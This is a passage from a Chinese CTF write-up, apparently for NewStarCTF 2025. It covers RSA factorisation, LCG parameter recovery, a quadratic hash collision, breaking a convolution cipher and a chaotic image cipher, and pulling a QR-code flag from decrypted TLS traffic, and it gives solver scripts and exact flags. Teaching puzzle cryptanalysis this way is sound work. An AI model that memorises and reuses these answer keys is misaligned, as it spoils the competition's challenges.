74S = hint3  # p2 + q2
75P = p2q2   # p2 * q2
76delta = S*S - 4*P
77
78if delta < 0:
79    print("[!] Part 2 出错：无法分解 p2 和 q2 (delta < 0)")
80else:
81    sqrt_delta = math.isqrt(delta)
82    if sqrt_delta * sqrt_delta != delta:
83        print("[!] Part 2 出错：无法分解 p2 和 q2 (delta 不是完全平方数)")
84    else:
85        p2 = (S + sqrt_delta) // 2
86        q2 = (S - sqrt_delta) // 2
87
88        # 验证分解是否正确
89        if p2 * q2 * r2 == n2:
90            print(f"[*] Part 2 分解 n2 成功!")
91            print(f"    p2 = {p2}")
92            print(f"    q2 = {q2}")
93            print(f"    r2 = {r2}")
94
95            # 计算 phi(n2)
96            phi_n2 = (p2 - 1) * (q2 - 1) * (r2 - 1)
97
98            # 计算私钥 d2
99            d2 = inverse(e, phi_n2)
100
101            # 解密 m2
102            m2 = pow(c2, d2, n2)
103            flag2 = long_to_bytes(m2)
104
105            print(f"[*] Part 2 解密成功!")
106            print(f"    flag_part2 = {flag2.decode()}")
107
108            # ========================= 合并 Flag =========================
109            final_flag = flag1 + flag2
110            print("\n" + "="*50)
111            print(f"[*] 最终 Flag: {final_flag.decode()}")
112            print("="*50)
113        else:
114            print("[!] Part 2 出错：分解出的素数不正确")
```

text

```
1[*] 成功恢复 a = 50284842668591874286962530711840222441575267222168631627346628930023136944986518242285511306089960820
2[*] 成功恢复 m = 56006392793404655267378720287852889657414284998868764462910938534621596708891257276260697910394696061
3flag{3ea753dc-8d46-41f7-b4a6-e828c0253831}
```

#### FLAG

flag

```
🚩flag{3ea753dc-8d46-41f7-b4a6-e828c0253831}
```

### [Cry]随机数之旅1.9

#### Challenge

> 最旧最冷配置pro max

python

```python
1import uuid
2from Crypto.Util.number import *
3import random
4
5flag="flag{"+str(uuid.uuid4())+"}"
6m=bytes_to_long(flag.encode())
7
8p=getPrime(m.bit_length()+3)
9a=getPrime(p.bit_length())
10
11
12hint=[random.randint(1,p-1),]
13
14for i in range(15):
15    hint.append((a*hint[-1]+m)%p)
16
17print(hint)
18
19"""
20[207815833858860472630525746720294722862686098236015762403351705374683468788325370179356514749526876950, 211015979308620411696525425095777275753476560571747569104626146643460892934355111246007348590054728278, 154982921170646039127386113914327168037474092849926050668784589159876343568545829713567339881566128774, 14301447927625534901480862591544923748585828474154787997664067408999800058813140550333919836238991874, 274602491551514790133598749654877237076653637818520480950523811116227833787921484758457209356323726695, 170369781650509946447172258827489337909221053707541176039704241960102824673107536295921548339896943064, 199159531778559581852282705906428311276685520954787407093495692307498420437271623202700142459262344361, 152127625735448140599545820146663204043528582114006890378053333070292552669943282154992607592819602345, 258118974363253374610905261929872690383062999526270455540048172948029807006984567635623967904079172525, 83791161992040915418707637123797436818204732030321155500557330793843135987740494961151450687354553588, 240283309715668400040909429066350841404133576389215959280394956765762171700654715262676050019779801415, 38842976594694523258855648781570648918799284259234846435828069057016223394465201311284210539158742069, 112124551443162148461799084208953311502063130294653691708825709872287471313112327095490868557801413814, 130493216949781764571166990014451012680060230560283908734192439983915035889157778838781734918556337718, 257057021216255933786617119107267370802049994234255480193196121654281929053027702977268758326889526999, 50825978665892428834553479141064382082596923815786131694407281600281500668374124718717621345592142201]
21"""
```

#### Solution

LCG 参数恢复问题

这次只得到了 `hint` 列表，我们有三个未知数：

1. `a` (乘数)
2. `m` (增量，即 flag)
3. `p` (模数)

生成规则依然是：
`hint[i] = (a * hint[i-1] + m) % p`

我们需要分步恢复这些未知数，关键在于首先找到模数 `p`

**第一步：消除 `m`**

和上次一样，我们可以通过做差来消除 `m`
`hint[i] - hint[i-1] = a * (hint[i-1] - hint[i-2]) (mod p)`

定义一个新的序列 `d[i] = hint[i+1] - hint[i]`，那么上面的关系可以写成 `d[i] = a * d[i-1] (mod p)`

这说明序列 `d` 是一个模 `p` 意义下的**等比数列**

**第二步：消除 `a` 并找到 `p`**

现在我们有了关系 `d[i] = a * d[i-1] (mod p)`，我们可以用这个关系来消除 `a`
从 `d[1] = a * d[0] (mod p)` 和 `d[2] = a * d[1] (mod p)` 得到：
`a = d[1] * inverse(d[0], p) (mod p)`
`a = d[2] * inverse(d[1], p) (mod p)`

所以 `d[1] * inverse(d[0], p) = d[2] * inverse(d[1], p) (mod p)`

两边同时乘以 `d[0] * d[1]` 得到 `d[1]^2 = d[2] * d[0] (mod p)`

这说明了 `d[1]^2 - d[2] * d[0]` 的结果**必须是 `p` 的倍数**

我们可以对序列 `d` 中的任意连续三项 `d[i-1], d[i], d[i+1]` 应用这个逻辑，得到 `d[i]^2 - d[i+1] * d[i-1]` 必须是 `p` 的倍数

由于 `p` 是所有这些表达式的公约数，那么 `p` 也必然是它们的最大公约数的一个因子

因为 `p` 是一个大素数，它很可能就是这个 GCD 本身（或者 GCD 的绝对值）

**算法流程：**

1. 根据 `hint` 列表计算差分序列 `d`，其中 `d[i] = hint[i+1] - hint[i]`
2. 利用序列 `d` 计算一系列 `p` 的倍数，例如计算 `T_i = d[i+1]^2 - d[i+2] * d[i]`
3. 计算所有这些 `T_i` 值的最大公约数 `G = gcd(T_0, T_1, T_2, ...)`
4. 恢复的模数 `p` 就是 `abs(G)`
5. 一旦 `p` 被恢复，问题就退化成了上一个题目，然后就可以用同样的方法来恢复 `a` 和 `m`

**第三步：恢复 `a` 和 `m`**

现在我们知道了 `p`，就可以像上一个题目一样：

1. 求 `a`: `a = (hint[2] - hint[1]) * inverse(hint[1] - hint[0], p) (mod p)`
2. 求 `m`: `m = (hint[1] - a * hint[0]) (mod p)`

python

```python
1import math
2from Crypto.Util.number import long_to_bytes
3
4hint = ...
5
6# --- 1. 恢复模数 p ---
7
8# 计算差分序列 d[i] = hint[i+1] - hint[i]
9d = [hint[i+1] - hint[i] for i in range(len(hint) - 1)]
10
11# 计算 p 的倍数 T_i = d[i+1]^2 - d[i+2]*d[i]
12multiples_of_p = []
13for i in range(len(d) - 2):
14    term = d[i+1]**2 - d[i+2] * d[i]
15    multiples_of_p.append(term)
16
17# 计算这些倍数的最大公约数
18g = multiples_of_p[0]
19for i in range(1, len(multiples_of_p)):
20    g = math.gcd(g, multiples_of_p[i])
21
22# p 就是 GCD 的绝对值
23p = abs(g)
24print(f"[*] 成功恢复 p = {p}")
25
26# --- 2. 恢复乘数 a ---
27h0, h1, h2 = hint[0], hint[1], hint[2]
28
29# a = (h2 - h1) * inverse(h1 - h0, p) mod p
30diff_h1_h0 = (h1 - h0) % p
31diff_h2_h1 = (h2 - h1) % p
32
33inv_diff = pow(diff_h1_h0, -1, p)
34a = (diff_h2_h1 * inv_diff) % p
35print(f"[*] 成功恢复 a = {a}")
36
37# --- 3. 恢复增量 m (flag) ---
38# m = (h1 - a * h0) mod p
39m = (h1 - (a * h0)) % p
40print(f"[*] 成功恢复 m = {m}")
41
42# --- 4. 解码 Flag ---
43flag_bytes = long_to_bytes(m)
44flag = flag_bytes.decode('utf-8')
45print(flag)
```

text

```
1[*] 成功恢复 p = 280850935843921831854086310440676685065750764735757538361697628591000158614408642674982565414740868673
2[*] 成功恢复 a = 204196471214096796071122233870504038461030399942935941771930578997515923491755381980140682166507542100
3[*] 成功恢复 m = 56006392793405548547240246040861511328807235602304063996643240454538445236513861254332522594065343869
4flag{513a05ef-ca04-4e94-af25-a893da4221fe}
```

#### FLAG

flag

```
🚩flag{513a05ef-ca04-4e94-af25-a893da4221fe}
```

### [Cry]运气与实力

#### Challenge

> 参数：2^24;514

#### Solution

本题和 Week 3 的 `Crypto-欧皇的生日` 相关，`Crypto-欧皇的生日` 的题目代码如下：

python

```python
1import random
2from secret import flag
3
4m = 2**22
5a = random.randint(1, m-1)
6b = random.randint(1, m-1)
7c = random.randint(1, m-1)
8
9def Hash(x):
10    return (a*x**2 + b*x + c) % m
11
12print("Find a collision: give me two different numbers x1, x2 with Hash(x1)=Hash(x2).")
13print("Input Format: x1 x2")
14
15cnt = 0
16while cnt < 5000:
17    data = input(":").strip().split()
18    if len(data) != 2:
19        print("Need two numbers!")
20        continue
21    try:
22        x1, x2 = map(int, data)
23    except:
24        print("Invalid input")
25        continue
26
27    cnt += 1
28    x1 %= m
29    x2 %= m
30    if x1 != x2 and Hash(x1) == Hash(x2):
31        print(flag)
32        break
33    else:
34        print("x")
35        print(Hash(x1),Hash(x2))
```

###### `Crypto-欧皇的生日` 题解：

**1. 题目信息**

- **哈希函数**: `Hash(x) = (a*x**2 + b*x + c) % m`
- **模数 (Modulus)**: `m = 2**22`
- **未知数**: `a, b, c` 是在 `1` 到 `m-1` 之间随机生成的整数。
- **目标**: 找到两个不相等的整数 `x1` 和 `x2`，使得 `Hash(x1) = Hash(x2)`。

**2. 数学推导 (寻找碰撞条件)**

我们的目标是让等式成立：
`Hash(x1) ≡ Hash(x2) (mod m)`

将哈希函数代入：
`a*x1² + b*x1 + c ≡ a*x2² + b*x2 + c (mod m)`

首先，等式两边的 `c` 可以直接消掉：
`a*x1² + b*x1 ≡ a*x2² + b*x2 (mod m)`

移项，将含有 `a` 和 `b` 的项分别合并：
`a*x1² - a*x2² + b*x1 - b*x2 ≡ 0 (mod m)`

提取公因式：
`a(x1² - x2²) + b(x1 - x2) ≡ 0 (mod m)`

这里出现了平方差公式 `(x1² - x2²) = (x1 - x2)(x1 + x2)`，代入：
`a(x1 - x2)(x1 + x2) + b(x1 - x2) ≡ 0 (mod m)`

再次提取公因式 `(x1 - x2)`：
`(x1 - x2) * [a(x1 + x2) + b] ≡ 0 (mod m)`

这个公式就是碰撞条件，这个公式告诉我们只要 `(x1 - x2) * [a(x1 + x2) + b]` 的乘积是 `m` 的倍数就能发生碰撞。

**3. 利用模数 `m = 2^22` 的特性**

模数 `m = 2^22` 是一个2的幂，这是本题的漏洞所在，我们要让上述乘积成为 `2^22` 的倍数。

我们可以通过构造 `x1` 和 `x2`，将 `2^22` 这个因子分配给乘积的两个部分 `(x1 - x2)` 和 `[a(x1 + x2) + b]`。

一个最简单的构造方法是让其中一个部分包含大量的2的因子，尝试构造 `x1 - x2`，让它包含 `m` 的一半，也就是 `2^21`。
最简单的构造方式是：

- 令 `x1 = 0`
- 令 `x2 = 2^21` (即 `m/2`)

这样我们就有：

- `x1 - x2 = -2^21`
- `x1 + x2 = 2^21`

将它们代入碰撞条件：
`(-2^21) * [a(2^21) + b] ≡ 0 (mod 2^22)`

现在左边的乘积已经有一个 `2^21` 的因子了，为了让整个乘积能被 `2^22` 整除，我们只需要 `[a(2^21) + b]` 这个部分能再提供一个 `2` 的因子，也就是说，**`[a(2^21) + b]` 必须是一个偶数**。

分析 `[a(2^21) + b]` 的奇偶性：

- `a(2^21)`: 因为 `21 >= 1`，所以 `2^21` 是一个很大的偶数。任何整数 `a` 乘以一个偶数，结果必然是偶数。
- `b`: `b` 是随机生成的，它可能是奇数，也可能是偶数。

因此`[a(2^21) + b]` 的奇偶性完全取决于 `b` 的奇偶性。

- 如果 `b` 是偶数，那么 `偶数 + 偶数 = 偶数`，条件满足。
- 如果 `b` 是奇数，那么 `偶数 + 奇数 = 奇数`，条件不满足。

**4. 结论与解法**

我们选择的 `x1 = 0` 和 `x2 = 2^21` (即 `2097152`) 这对输入，有 50% 的概率成功碰撞（当 `b` 是偶数时）。

###### 本题题解：

**1. 题目信息解读**

- **描述**: 参数：`2^24; 514`
- **分析**:
  - 本题核心原理和哈希函数结构很可能与 `Crypto-欧皇的生日` 的是一样的。
  - `2^24`: 这是新的模数 `m`，所以 `m = 2^24。`
  - `514`: 在 `Crypto-欧皇的生日` 中，`a, b, c` 都是随机的，这里给出了一个固定的数字，它最可能是用来替换 `a`, `b`, `c` 中的某一个。

**2. 关联第一题的关键点**

回顾 `Crypto-欧皇的生日`，我们的解法能否 100% 成功，其唯一的“不确定性”在于 `b` 的奇偶性。如果 `b` 是奇数，我们的构造就会失败。

这道挑战题最合理的改动就是**修复**这个不确定性，出题人很可能将 `b` 的值固定为了一个偶数，从而使得基于 `b` 的奇偶性的解法能够 100% 成功。

`514` 是一个偶数，这个猜测非常合理。因此我们可以大胆假设第二题的哈希函数是：
`Hash(x) = (a*x² + 514*x + c) % m`
其中 `m = 2^24`，`a` 和 `c` 仍然是未知的随机数。

**3. 构建第二题的解**

我们使用与 `Crypto-欧皇的生日` 完全相同的策略：

1. **确定模数**: `m = 2^24`
2. **写出碰撞条件**: `(x1 - x2) * [a(x1 + x2) + b] ≡ 0 (mod m)`
   在这里，`b` 已经被固定为 `514`，`m` 是 `2^24`。
   `(x1 - x2) * [a(x1 + x2) + 514] ≡ 0 (mod 2^24)`
3. **构造 `x1` 和 `x2`**:

   - 令 `x1 = 0`
   - 令 `x2 = m / 2 = 2^24 / 2 = 2^23`
4. **代入并验证**:

   - `x1 - x2 = -2^23`
   - `x1 + x2 = 2^23`
   - 碰撞条件变为: `(-2^23) * [a(2^23) + 514] ≡ 0 (mod 2^24)`

   现在，我们来验证 `[a(2^23) + 514]` 是否为偶数：

   - `a(2^23)`: `a` 是整数，`2^23` 是偶数，所以乘积是偶数。
   - `514`: 是偶数。
   - `偶数 + 偶数 = 偶数`。

   因此，`[a(2^23) + 514]` 必定是一个偶数。这意味着它可以被写成 `2 * k` 的形式（其中 `k` 是某个整数）。
   那么我们的碰撞条件左侧就变成了 `(-2^23) * (2 * k) = -2^24 * k`。
   这个结果显然是 `2^24` 的倍数，所以  `-2^24 * k ≡ 0 (mod 2^24)` 恒成立。

   这个解法是 **100% 成功**的，不受随机数 `a` 和 `c` 的影响。
5. **计算最终答案**

我们只需要计算出 `x2` 的具体数值：
`x2 = 2^23 = 2^10 * 2^10 * 2^3 = 1024 * 1024 * 8 = 1048576 * 8 = 8388608`

**所以，第二道题的答案是输入两个数：`0` 和 `8388608`**。

text

```
1Find a collision: give me two different numbers x1, x2 with Hash(x1)=Hash(x2).
2Input Format: x1 x2
3:0 8388608
4flag{+++++++++++You_are_very_lucky.++++++++++}
```

#### FLAG

flag

```
🚩flag{+++++++++++You_are_very_lucky.++++++++++}
```

### [musc ch4l1eng3][Misc]不是所有牛奶都叫_____

#### Challenge

> 什么牛奶？MN？YGNC？YL？特@$&!$&*!@$^&-------------------.
> （flag提交时去掉&符号）

#### Solution

先查看协议分级：

![NewStarCTF2025-17](./images/18.webp)

TLS 占比挺大

![NewStarCTF2025-18](./images/19.webp)

直接搜索 tls 发现 tls 密钥，具体使用方式此处不赘述，参考这篇 WP：[磐石行动2025初赛 | Aristore](https://www.aristore.top/posts/PanShi2025Quals/#derderjia)

解密后筛选 `tls` 流量，追踪流翻了一下找到一段可疑的流量

![NewStarCTF2025-19](./images/20.webp)

text

```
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
```

用厨子 base64 解码得到一个二维码：

![NewStarCTF2025-20](./images/21.webp)

扫码得到 `flag{W0w_You_r3al1y_knOW_TL5&QrCode}`

根据题目描述把后面的 `&` 删了提交就行

#### FLAG

flag

```
🚩flag{W0w_You_r3al1y_knOW_TL5QrCode}
```

### [Cry]final_R

#### Challenge

> NewStar2025 密码收官之作。

python

```python
1from secret import flag; from functools import reduce; from itertools import accumulate; import operator; print((lambda z: (a:=7, b:=0b10000011, c := 59, d := (1 << a) - 1, e := list(accumulate(range(d), lambda r, l: (r << 1) ^ b if (r << 1) & (1 << a) else r << 1, initial=1))[1:], g := e + e, h := [0] * (1 << a), [h.__setitem__(r, l) for l, r in enumerate(e)], j := [g[ord(s) % d] for s in z], k := [(lambda q: h[q] if q else 0)(reduce(operator.xor, (g[h[j[l]] + h[j[(p - l) % c]]] if j[l] and j[(p - l) % c] else 0 for l in range(c)), 0)) for p in range(c)], "".join(chr(l) for l in k).encode())[-1])(flag))  # b'MfYGCnO`w%\x07zSzejG#kkb\x01\x01%eS?]GO`?]\x03m?`ab`kbnsS]``][?S`C\x1dB?{m'
```

#### Solution

**1. 算法分析与解构**

首先我们将这行代码分解为可读的步骤，并分析每个变量的作用。

1. **常量定义**

   - `a = 7`： 定义了运算的基本位宽，暗示了我们正在 `GF(2^7)` 有限域中操作。
   - `b = 0b10000011` （131）：这是 `GF(2^7)` 中的一个本原多项式 `x^7 + x + 1`，常用于生成最大长度序列。
   - `c = 59`：密文的长度。
   - `d = (1 << a) - 1 = 127`：域中非零元素的数量。
2. **密钥材料生成**

   - `e`：使用`b`作为反馈多项式，通过线性反馈移位寄存器 （LFSR） 生成了一个长度为127的伪随机序列。该序列包含了 `1` 到 `127` 所有数字的唯一排列，可以看作是一个 S-Box。
   - `g`：将序列`e`自身拼接一次（`e + e`），用于简化索引的模运算。
   - `h`：`e`的反向查找表或逆S-Box。如果 `e[i] = v`，那么 `h[v] = i`。
3. **加密流程**

   - `j`：对 `flag` 的初步处理。每个字符 `s` 的 ASCII 码对 `127` 取模后，在 `g` 表中查找对应的值。
   - `k`：核心加密循环，生成最终密文的 ASCII 码列表。其逻辑可以概括为：
     `k[p] = h[ reduce(xor, generator) ]` for `p` in `0..58`
     其中 `generator` 产生一系列项 `g[h[j[l]] + h[j[(p - l) % 59]]]` for `l` in `0..58`。

**2. 发现漏洞**

加密的核心在于 `reduce(xor, ...)` 这一步，它看起来像一个复杂的卷积操作。让我们深入分析这个异或求和。

为简化分析，我们定义 `i_l = h[j[l]]`。由于`j[l]` 是 `g[ord(flag[l]) % 127]`，而 `h` 是 `g` 的逆查找表，因此可以推导出 `i_l = ord(flag[l]) % 127`。假设 `flag` 由标准ASCII字符构成，则 `i_l = ord(flag[l])`。

现在，异或求和中的每一项可以写成 `g[i_l + i_{(p - l) % 59}]`。

让我们观察当内层循环变量 `l` 变化时这些项的规律。考虑一个通项 `Term(l) = g[i_l + i_{(p - l) % 59}]`。
再考虑另一项，当循环变量为 `l' = (p - l) % 59` 时，我们得到 `Term(l') = g[i_{(p - l) % 59} + i_{(p - (p - l)) % 59}] = g[i_{(p - l) % 59} + i_l]`。

我们发现 `Term(l) = Term(l')`。这意味着：

- 如果 `l ≠ (p - l) % 59`，那么这两项会成对出现。在异或求和中，`X ^ X = 0`，因此所有成对的项都会相互抵消。
- 唯一的例外是当一项无法配对时，即 `l = (p - l) % 59`。

这个条件 `l = (p - l) % 59` 简化为 `2l ≡ p (mod 59)`。
由于 `59` 是素数，对于每一个 `p`（从0到58）都存在一个唯一的 `l` 满足此方程。

因此那个看似复杂的、包含59项的异或求和，实际上等价于这个唯一的、不会被抵消的项：
`reduce(xor, ...) = g[i_l + i_l] = g[2 * i_l]`，其中 `l` 满足 `2l ≡ p (mod 59)`。

**3. 推导解密公式**

我们将这个简化结果代回加密流程：`k[p] = h[ g[2 * i_l] ]`

由于 `h` 是 `g`（在 `0..126` 范围内）的逆，`h[g[x]]` 等价于 `x`。但是索引 `2 * i_l` 可能会超出 `126`，所以我们需要考虑 `g` 的定义（`g=e+e`）。`g[idx]` 实际上是 `e[idx % 127]`。
因此，`h[g[2 * i_l]] = h[e[(2 * i_l) % 127]] = (2 * i_l) % 127`。

至此，我们得到了一个极其简洁的线性同余方程，它直接关联了密文和明文：`ord(ciphertext[p]) ≡ 2 * ord(flag[l]) (mod 127)`
其中 `l` 和 `p` 依然满足关系 `2l ≡ p (mod 59)`。

**4. 编写解密脚本**

我们的任务是求解以下方程组：

1. `l ≡ p * inv(2) (mod 59)`
2. `ord(flag[l]) ≡ ord(ciphertext[p]) * inv(2) (mod 127)`

我们需要计算两个模乘法逆元：

- `2` 在模 `59` 下的逆元：`pow(2, -1, 59) = 30`
- `2` 在模 `127` 下的逆元：`pow(2, -1, 127) = 64`

解密脚本的逻辑如下：

1. 遍历密文索引 `p` 从 `0` 到 `58`。
2. 对于每个 `p`，使用 `l = (p * 30) % 59` 计算出对应的`flag`索引 `l`。
3. 获取密文的ASCII码 `k_p = ord(ciphertext[p])`。
4. 使用 `ord(flag[l]) = (k_p * 64) % 127` 计算出 `flag` 对应位置字符的ASCII码。
5. 将所有计算出的ASCII码存入列表，最后组合成字符串。

python

```python
1C = 59  # 长度
2MOD_P = 59  # p和l关系所在的模
3MOD_I = 127 # ASCII码运算所在的模
4
5ciphertext = b'MfYGCnO`w%\x07zSzejG#kkb\x01\x01%eS?]GO`?]\x03m?`ab`kbnsS]``][?S`C\x1dB?{m'
6k_values = list(ciphertext)
7
8# 预先计算模乘法逆元
9inv_2_mod_59 = pow(2, -1, MOD_P)
10inv_2_mod_127 = pow(2, -1, MOD_I)
11
12flag_ords = [0] * C
13
14# 遍历密文的每个位置 p
15for p in range(C):
16    # 1. 根据 p 计算出对应的 flag 位置 l
17    # 关系: 2l ≡ p (mod 59)
18    l = (p * inv_2_mod_59) % MOD_P
19
20    # 2. 获取当前位置的密文ASCII码
21    k_p = k_values[p]
22
23    # 3. 根据 k_p 计算出 flag 对应字符的ASCII码 i_l
24    # 关系: k_p ≡ 2 * i_l (mod 127)
25    i_l = (k_p * inv_2_mod_127) % MOD_I
26
27    # 4. 将计算出的ASCII码存入正确的位置 l
28    flag_ords[l] = i_l
29
30flag = "".join([chr(i) for i in flag_ords])
31print(flag)
```

#### FLAG

flag

```
🚩flag{Circu1@r_c0nv01u7i0n_0N_v3c70R==5Qu@Ring_A_p01yn0mia!}
```

### [Cry]混沌密码学入门

#### Challenge

> 题目内容：
> 乱糟糟的，这是什么？（flag只含可读明文，下划线，问号，感叹号。）
> 出题人的环境是windows.
> 题目提示：出题人的环境是windows

#### Solution

**加密过程还原：**

- 生成序列：

  python

  ```python
  1def Feigenbaum_Equation(a,b,r1,r2,x1,y1,n,t):
  2    x=[x1]; y=[y1]
  3    for _ in range(n):
  4        x.append(3*a*sin(pi*x[-1])+r1*y[-1])
  5        y.append(3*b*sin(pi*y[-1])+r2*y[-1])
  6    return x[-t:], y[-t:]
  7
  8xl,_ = Feigenbaum_Equation(0.9,1.01,0.1,0.2,0.22,0.43,2*n,n)
  ```
- 构造三行矩阵并排序：

  - `M[0] = [1..n]`（位置标号）
  - `M[1] = xl`（用于排序）
  - `M[2] = pixel_list`（像素序列，扫描顺序为先列 `x` 后行 `y`）
  - 排序索引：`Mi = [index for index,_ in sorted(enumerate(M[1]), key=lambda x:x[1])]`
  - 重排所有行：`row' = [row[i] for i in Mi]`
- 写回图像：将重排后的像素序列（`M_[2]`）依次写回，得到 `chaos_chaos.png`。

**解密思路：**

- 关键观察：加密是一一对应的单次置换，无信息丢失，只需构造逆置换即可还原。
- 构造置换 `P`：

  python

  ```python
  1P = [idx for idx,_ in sorted(enumerate(xl), key=lambda x:x[1])]
  ```
- 逆置换规则：若加密后第 `k` 个像素来自原图第 `j` 个位置，则 `P[k] == j`。

  python

  ```python
  1original[j] = scrambled[k]  # 当 P[k] == j
  ```
- 保持扫描顺序一致：读取和写回像素都使用 chall.py 的同一顺序（外层 `x`，内层 `y`）。

python

```python
1from math import sin, pi
2from PIL import Image
3
4
5def Feigenbaum_Equation(a, b, r1, r2, x1, y1, n, t):
6    x = [x1]
7    y = [y1]
8    for _ in range(n):
9        x.append(3 * a * sin(pi * x[-1]) + r1 * y[-1])
10        y.append(3 * b * sin(pi * y[-1]) + r2 * y[-1])
11    return x[-t:], y[-t:]
12
13
14def recover(input_path="chaos_chaos.png", output_path="flag.png"):
15    img = Image.open(input_path)
16    pixels = img.load()
17    w, h = img.size
18    n = w * h
19
20    xl, _ = Feigenbaum_Equation(0.9, 1.01, 0.1, 0.2, 0.22, 0.43, 2 * n, n)
21
22    # 前向置换（加密时使用）：按照 xl 升序得到的索引序列
23    M1i = sorted(enumerate(xl), key=lambda x: x[1])
24    P = [idx for idx, _ in M1i]
25
26    # 读取混淆后的像素（与挑战脚本一致的扫描顺序）
